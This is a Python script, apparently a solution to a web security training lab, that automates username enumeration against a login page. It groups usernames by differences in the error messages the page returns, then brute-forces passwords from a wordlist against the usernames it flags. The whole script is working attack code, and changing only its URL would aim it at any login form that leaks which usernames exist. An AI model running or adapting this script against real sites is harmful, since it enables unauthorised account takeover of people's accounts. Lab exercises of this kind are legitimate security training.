"""
Task: Perform automated username enumeration by detecting subtle differences in login responses.

Description:
    1. The username_enumeration function iterates through a username list and collects the returned error messages.
    2. It automatically groups usernames based on unique response messages.
    3. Any username producing a different response is flagged as potentially valid.
    4. The bruteforce_password function then automatically attempts passwords only against the identified valid username.
"""

import requests
from bs4 import BeautifulSoup
from collections import defaultdict

url = "https://0aac004f03449817828f383f00c80001.web-security-academy.net/login"
session = requests.session()


def get_error_message(response_text):
    soup = BeautifulSoup(response_text, "html.parser")
    error = soup.find("p", class_="is-warning")
    if error:
        return error.get_text(strip=True)
    return "NO_ERROR_MESSAGE"


def username_enumeration():
    response_groups = defaultdict(list)

    with open("./credentials/usernames.txt", "r") as f:
        for line in f:
            username = line.strip()
            payload = {
                "username": username,
                "password": "invalid_password_123"
            }

            response = session.post(url, data=payload)
            error_message = get_error_message(response.text)

            response_groups[error_message].append(username)

    # Detect anomalous response (likely valid username)
    if len(response_groups) > 1:
        sorted_groups = sorted(response_groups.items(), key=lambda x: len(x[1]))
        likely_valid_group = sorted_groups[0]   # smallest group
        likely_valid_users = likely_valid_group[1]

        print("[+] Potential valid username(s) detected:")
        for user in likely_valid_users:
            print(f"    -> {user}")

        return likely_valid_users

    else:
        print("[-] No response differences detected.")
        return []


def bruteforce_password(username):
    print(f"\n[+] Starting password brute force for: {username}\n")

    with open("./credentials/passwords.txt", "r") as f:
        for line in f:
            password = line.strip()
            payload = {
                "username": username,
                "password": password
            }

            response = session.post(url, data=payload)

            if "Invalid username or password" not in response.text:
                print(f"[+] Valid credentials found: {username}:{password}")
                return

    print("[-] Password not found.")


if __name__ == "__main__":
    valid_usernames = username_enumeration()

    for user in valid_usernames:
        bruteforce_password(user)